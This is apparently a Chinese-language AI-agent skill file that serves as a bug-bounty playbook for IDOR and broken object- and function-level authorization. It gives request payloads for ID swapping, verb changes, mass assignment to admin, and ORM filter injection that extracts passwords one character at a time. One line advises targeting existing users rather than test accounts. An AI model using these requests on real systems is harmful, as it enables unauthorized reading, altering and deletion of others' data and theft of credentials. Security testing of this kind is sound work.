---
name: idor-broken-object-authorization
description: >-
  IDOR 与对象级授权失效测试手册。当请求暴露对象标识符、租户边界、可写字段，或缺少对象级授权检查时使用。
---

# SKILL：IDOR / 对象级授权失效 — 专家攻击手册

> **AI 加载指令**：IDOR 是排名第一的 bug bounty 发现。本技能涵盖不明显的 IDOR 攻击面、所有攻击向量（不仅是 URL 参数）、A-B 测试方法论、BOLA 与 BFLA 的区别、将 IDOR 串联以扩大影响，以及测试人员反复遗漏的内容。

---

## 1. IDOR、BOLA 与 BFLA 的区别

| 术语 | 含义 | 影响 |
|---|---|---|
| IDOR | 不安全的直接对象引用 | 读取/修改其他用户的数据 |
| BOLA | 对象级授权失效（OWASP API Top 10 A1） | 与 IDOR 相同，API 术语 |
| BFLA | 功能级授权失效 | 低权限用户访问高权限功能（例如管理端点） |

**关键区别**：
- BOLA = 访问你不应拥有的**对象**（属于其他用户的数据）
- BFLA = 访问你不应被授权的**功能**（管理 CRUD 操作、批量操作、用户管理）

---

## 2. 在哪里寻找对象 ID（所有位置）

不要只停留在 URL 路径参数——ID 会出现在：

```
URL path:        GET /api/v1/users/1234/profile
URL query:       GET /orders?order_id=982
Request body:    {"userId": 1234, "action": "view"}
JSON fields:     {"resource": {"id": 5678, "type": "invoice"}}
Headers:         X-User-ID: 1234
                 X-Account-ID: 9999
Cookies:         user_id=1234; account=org_5678
GraphQL args:    query { user(id: "1234") { ... } }
Form fields:     <input name="documentId" value="5678">
WebSocket msgs:  {"event":"subscribe","channel_id":9999}
```

---

## 3. A-B 测试方法论

最系统化的 IDOR 测试方法：

```
Step 1: Create two test accounts: UserA and UserB
Step 2: Perform all actions as UserA, capture all requests
        (profile edit, order view, password change, file access, etc.)
Step 3: Note every object ID created or accessed by UserA
Step 4: Authenticate as UserB
Step 5: Replay UserA's requests using UserB's session token
Step 6: If UserB can read/modify UserA's data → BOLA confirmed

Victim matters: for real bugs, target existing users, not test accounts.
Report evidence: show UserA owns the resource, UserB accessed it.
```

---

## 4. ID 类型及其含义

| ID 模式 | 示例 | 说明 |
|---|---|---|
| 顺序整数 | `id=1001` → `id=1002` | 容易预测，命中率高 |
| UUID v4 | `550e8400-...` | 需要从其他端点找到 UUID |
| UUID v1 | 基于时钟的 UUID | 可按时间预测！提取时间戳/MAC |
| 来自自身数据的 GUID | 响应中可见 | 先从自己的账户数据中收集所有 UUID |
| 哈希 ID | `md5(user_id)` | 尝试对顺序整数做哈希 |
| 编码 ID | base64(`{"id":1001}`) | 解码 → 修改 → 重新编码 |
| 复合 ID | `/api/users/1/orders/5` | 两个 ID 可能都可独立验证 |

---

## 5. 水平 vs 垂直权限提升

**水平**：UserA 访问 UserB 的数据（相同权限级别）
```
GET /api/account/1234/statement     ← you are user 5678
```

**垂直**：低权限用户访问仅管理员可用的功能
```
POST /api/admin/users/delete        ← normal user calling admin endpoint
GET /api/admin/all-users
PUT /api/users/1234/role {"role":"admin"}
```

**组合**：授予权限提升的低权限 IDOR
```
GET /api/v1/users/1/details → read admin user's auth token
```

---

## 6. HTTP 方法升级

当 `GET /resource/1234` 受到正确限制时，测试所有其他动词：

```http
GET    /api/v1/users/UserA_ID    ← might be blocked
POST   /api/v1/users/UserA_ID    ← different code path, might not check authz
PUT    /api/v1/users/UserA_ID    ← update another user's data
DELETE /api/v1/users/UserA_ID    ← delete another user's account
PATCH  /api/v1/users/UserA_ID    ← partial update (often missed in authz checks)
```

**为何有效**：授权逻辑通常按方法分别实现，开发者会遗漏边界情况。

---

## 7. 参数污染与类型混淆

当校验了 `id=1234` 时，尝试：
```
id[]=1234&id[]=5678          ← array — app may use first or last
id=5678&id=1234              ← duplicate — app may prefer first or last
{"id": "1234"}               ← string vs int: might hit different code path
{"id": [1234]}               ← array in JSON
{"userId": 1234, "id": 5678} ← two ID fields — which is used for authz?
```

**JSON 类型混淆**：
```json
{"userId": "1234"}   vs   {"userId": 1234}
```
某些 ORM 在查询中会区别对待字符串与整数。

---

## 8. BFLA（功能级）攻击

### 常见需测试的 BFLA 端点

```http
# User management (admin-only in design):
GET /api/v1/admin/users
DELETE /api/v1/users/{any_user_id}
PUT /api/v1/users/{user_id}/role

# Bulk operations:
POST /api/v1/users/bulk-delete
GET /api/v1/export/all-data

# Billing/payment admin:
POST /api/v1/admin/subscription/modify
GET /api/v1/admin/payments/all

# Internal reporting:
GET /api/v1/reports/all-users-activity
```

### 如何发现隐藏的管理端点
1. 阅读 JS bundle——管理路由常暴露在前端代码中
2. 查看 API 文档（Swagger/OpenAPI）中的 "admin"、"internal"、"privileged" 标签
3. 枚举 `/api/v1/admin/**`、`/api/v1/manage/**`、`/api/v1/internal/**`
4. 对 API 基础路径使用 Burp 的 "Discover Content"
5. 如果可用，比较普通用户文档与管理部分文档

---

## 9. 间接 IDOR（引用链）

应用检查对**对象 A** 的权限，但不检查**被引用对象 B** 的所有权：

**示例**：
```
UserA has permission to read their own messages.
GET /api/messages/1234 → checks: "does user own message 1234?" ✓

But: messages have attachments.
GET /api/attachments/5678 → doesn't check: "does attachment belong to message owned by user?"
```

测试：不经父端点，直接通过其 ID 访问附件/子资源。

**GraphQL 变体**：在不进行单独授权的情况下内联查询关联对象：
```graphql
query {
  myProfile {
    followers {
      privateEmail    ← accessing private field of OTHER users via relationship
    }
  }
}
```

---

## 10. 批量赋值 → 权限提升

当 POST/PUT 接收 JSON 请求体时，底层模型中的属性即使未出现在官方 API 文档中也可能可被设置：

```json
POST /api/v1/register
{
  "username": "attacker",
  "email": "a@evil.com",
  "password": "password",
  "role": "admin",          ← hidden field
  "isAdmin": true,          ← hidden field
  "verified": true,         ← skip email verification
  "creditBalance": 9999     ← give self credits
}
```

**如何发现隐藏字段**：
1. 拦截管理员“创建用户”与普通“注册”请求——对比字段差异
2. 阅读 API 文档以了解所有可能字段
3. 如果可得，检查源代码（GitHub、JS bundle）
4. 用 Burp 模糊测试：添加常见属性名并检查返回 `200` 还是 `400`

---

## 11. 状态机滥用（业务逻辑 IDOR）

当资源具有状态时：
```
order.status: pending → confirmed → shipped → delivered
```

测试：能否跳过状态？
```
PUT /api/orders/1234 {"status": "delivered"}  ← from "pending"
PUT /api/orders/1234 {"status": "refunded"}   ← from "pending" (skip shipped)
```

能否设置其他用户的订单状态？
```
PUT /api/orders/UserA_order_id {"status": "cancelled"}  ← as UserB
```

---

## 12. IDOR 快速检查清单

```
□ Create 2 accounts (UserA + UserB)
□ Map all API calls that contain object IDs (Burp History export filter)
□ Test all HTTP verbs on each endpoint
□ Test ID in all locations: path, body, header, query, cookie
□ Try sequential IDs (−1, +1 from your own)
□ Try UUIDs/GUIDs collected from your own account data
□ Test sub-resources (attachments, comments, transactions)
□ Test admin endpoints directly (BFLA)
□ Test POST/PUT body for extra fields (mass assignment)
□ Compare JSON response field count vs documented fields (hidden fields)
□ Test state/status field modification
```

---

## 13. 系统化 IDOR 测试 — 8 个类别

| # | 类别 | 测试方法 |
|---|---|---|
| 1 | 直接 ID 引用 | 更改 URL 中的数字/UUID ID：`/api/users/123` → `/api/users/124` |
| 2 | 可预测的 UUID | 如果 UUID 是 v1（基于时间），相邻 ID 可被推算 |
| 3 | 批量操作 | `/api/users/bulk?ids=123,456`——添加其他用户的 ID |
| 4 | 导出/下载 | 导出端点泄漏其他用户数据：`/export?user_id=*` |
| 5 | 关联对象 IDOR | 将 `order.address_id` 改为其他用户的地址 |
| 6 | 资源替换 | 用其他用户的资源 ID 更新自己的资料 → 造成覆盖 |
| 7 | 写 IDOR | 用其他用户的 ID 执行 PUT/PATCH/DELETE——修改/删除其数据 |
| 8 | 嵌套对象 | `/api/orgs/1/users/2`——更改组织 ID 以访问其他组织的用户 |

### 测试流程

```
1. Create two test accounts (A and B)
2. Perform all CRUD operations as A, capture all request IDs
3. Replay each request replacing A's IDs with B's IDs
4. Check: Can A read B's data? Modify? Delete?
5. Test with: numeric IDs, UUIDs, slugs, encoded values
6. Test across: URL path, query params, JSON body, headers
```

---

## 14. ORM 过滤链泄漏

### Django ORM 过滤注入

```python
# Vulnerable: User.objects.filter(**request.data)
# Attacker sends: {"password__startswith": "a"}
# Django translates to: WHERE password LIKE 'a%'

# Character-by-character extraction:
POST /api/users/
{"username": "admin", "password__startswith": "a"}   → 200 (match)
{"username": "admin", "password__startswith": "b"}   → 404 (no match)
# Iterate through charset for each position

# Relational traversal:
{"author__user__password__startswith": "a"}
# Traverses: Author → User → password field

# On MySQL: ReDoS via regex
{"email__regex": "^(a+)+$"}  → CPU spike if match exists
```

### Prisma 过滤注入

```json
// Vulnerable: prisma.user.findMany({ where: req.body })
// Attacker sends nested include/select:
{
  "include": {
    "posts": {
      "include": {
        "author": {
          "select": {"password": true}
        }
      }
    }
  }
}
// Leaks password field through relation traversal
```

### Ransack（Ruby on Rails）

```
# Ransack allows search predicates via query params:
GET /users?q[password_cont]=admin
# Searches: WHERE password LIKE '%admin%'

# Character extraction:
GET /users?q[password_start]=a   → count results
GET /users?q[password_start]=ab  → narrow down
# Tool: plormber (automated Ransack extraction)
```
